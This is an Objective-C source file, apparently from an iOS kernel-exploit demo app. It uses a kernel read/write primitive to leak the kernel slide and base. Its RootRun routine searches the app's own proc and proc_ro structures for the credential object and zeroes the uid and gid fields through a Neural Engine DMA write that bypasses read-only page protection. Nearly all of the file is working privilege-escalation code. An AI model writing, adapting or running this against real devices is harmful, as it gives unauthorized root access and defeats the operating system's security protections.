#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (credential patch through the ANE hardware write path)

static BOOL RootReadBytes(uint64_t address, void* output, size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint32_t RootWord(const uint8_t* bytes, size_t index) {
    uint32_t value = 0;
    memcpy(&value, bytes + index * 4, sizeof(value));
    return value;
}

static NSString* RootHex(const uint8_t* bytes, size_t length) {
    NSMutableString* text = [NSMutableString stringWithCapacity:length * 2];
    for (size_t i = 0; i < length; ++i) [text appendFormat:@"%02x", bytes[i]];
    return text;
}

// Locate the posix_cred uid/gid run inside one candidate object: three
// consecutive u32 equal to uid (uid/ruid/svuid), then two consecutive u32
// equal to gid (rgid/svgid). Offsets are discovered by value, so no
// build-specific struct offset is assumed.
static BOOL RootMatchCred(const uint8_t* object, size_t size, uid_t uid, gid_t gid, uint32_t* uidOffOut, uint32_t* gidOffOut) {
    const size_t words = size / 4;
    for (size_t k = 0; k + 3 <= words; ++k) {
        if (RootWord(object, k) != (uint32_t)uid || RootWord(object, k + 1) != (uint32_t)uid || RootWord(object, k + 2) != (uint32_t)uid) continue;
        for (size_t j = k + 3; j + 2 <= words; ++j) {
            if (RootWord(object, j) != (uint32_t)gid || RootWord(object, j + 1) != (uint32_t)gid) continue;
            if (uidOffOut) *uidOffOut = (uint32_t)(k * 4);
            if (gidOffOut) *gidOffOut = (uint32_t)(j * 4);
            return YES;
        }
    }
    return NO;
}

// Scan one kernel object (proc_ro or proc) for pointer slots that reference a
// ucred-shaped object owned by this uid/gid pair.
static BOOL RootFindCred(uint64_t base, size_t scanSize, uid_t uid, gid_t gid, uint64_t* credOut, uint32_t* uidOffOut, uint32_t* gidOffOut, uint32_t* slotOut) {
    uint8_t* bytes = malloc(scanSize);
    if (!bytes) return NO;
    BOOL found = NO;
    if (RootReadBytes(base, bytes, scanSize)) {
        for (size_t off = 0; off + 8 <= scanSize && !found; off += 8) {
            uint64_t raw = 0;
            memcpy(&raw, bytes + off, sizeof(raw));
            uint64_t candidate = RCDemoPointerForAccess(raw);
            if (!candidate || !RCDemoKernelPointer(candidate)) continue;
            uint8_t object[0x100];
            if (!RootReadBytes(candidate, object, sizeof(object))) continue;
            uint32_t uidOff = 0, gidOff = 0;
            if (!RootMatchCred(object, sizeof(object), uid, gid, &uidOff, &gidOff)) continue;
            if (credOut) *credOut = candidate;
            if (uidOffOut) *uidOffOut = uidOff;
            if (gidOffOut) *gidOffOut = gidOff;
            if (slotOut) *slotOut = (uint32_t)off;
            found = YES;
        }
    }
    free(bytes);
    return found;
}

// Zero [address, address+length) word by word with the ANE hardware write
// primitive. Each word is read back afterwards. The ANE DMA path does not
// take the stage-1 permission fault that an EL1 store would on a read-only
// zone page, so this is the only write path used on credential memory.
static BOOL RootZeroANEWords(uint64_t address, size_t length, NSString** reason) {
    uint64_t start = address & ~UINT64_C(7);
    uint64_t end = (address + length + 7) & ~UINT64_C(7);
    for (uint64_t aligned = start; aligned < end; aligned += 8) {
        int status = krw_kzero64_ane(aligned);
        if (status != KRWStatusOK) {
            if (reason) *reason = [NSString stringWithFormat:@"ane zero64 %#llx failed (%d): %@", aligned, status, krw_last_error()];
            return NO;
        }
        uint64_t check = 0;
        if (!RootReadBytes(aligned, &check, sizeof(check)) || check != 0) {
            if (reason) *reason = [NSString stringWithFormat:@"ane zero64 %#llx did not stick: %#llx", aligned, check];
            return NO;
        }
    }
    return YES;
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start");
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      emit([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          emit([NSString stringWithFormat:@"layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      const RCDemoLayout* layout = RCDemoCurrentLayout();
      emit([NSString stringWithFormat:@"layout ok vaBits=%u procName=%#x", layout ? layout->kernel_va_bits : 0u, layout ? layout->proc_name : 0u]);
      pid_t pid = getpid();
      uid_t uid = getuid();
      gid_t gid = getgid();
      uint64_t proc = 0;
      if (!RCDemoResolveProcByPID(pid, &proc)) {
          emit(@"proc resolution failed");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t procRO = 0;
      BOOL haveRO = RCDemoReadPointer(proc + RCProcROOffset, &procRO) && procRO != 0;
      emit([NSString stringWithFormat:@"pid=%d uid=%d gid=%d proc=%#llx procRO=%#llx", pid, uid, gid, proc, procRO]);
      uint64_t cred = 0;
      uint32_t uidOff = 0, gidOff = 0, slot = 0;
      BOOL found = haveRO && RootFindCred(procRO, 0x100, uid, gid, &cred, &uidOff, &gidOff, &slot);
      if (found) {
          emit([NSString stringWithFormat:@"cred in procRO slot=%#x addr=%#llx", slot, cred]);
      } else {
          found = RootFindCred(proc, 0x1000, uid, gid, &cred, &uidOff, &gidOff, &slot);
          if (found) emit([NSString stringWithFormat:@"cred in proc slot=%#x addr=%#llx", slot, cred]);
      }
      if (!found) {
          emit(@"no matching ucred found");
          krw_deinit();
          finish(NO);
          return;
      }
      uint8_t credBytes[0x80];
      if (RootReadBytes(cred, credBytes, sizeof(credBytes))) emit([NSString stringWithFormat:@"cred[0..0x7f]=%@", RootHex(credBytes, sizeof(credBytes))]);
      emit([NSString stringWithFormat:@"uidOff=%#x gidOff=%#x", uidOff, gidOff]);
      NSString* reason = nil;
      if (!RootZeroANEWords(cred + uidOff, 12, &reason) || !RootZeroANEWords(cred + gidOff, 8, &reason)) {
          emit([NSString stringWithFormat:@"patch failed: %@", reason ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      uid_t newUid = getuid();
      gid_t newGid = getgid();
      emit([NSString stringWithFormat:@"after patch uid=%d gid=%d", newUid, newGid]);
      BOOL passed = (newUid == 0);
      if (krw_deinit() != KRWStatusOK) passed = NO;
      finish(passed);
    });
}
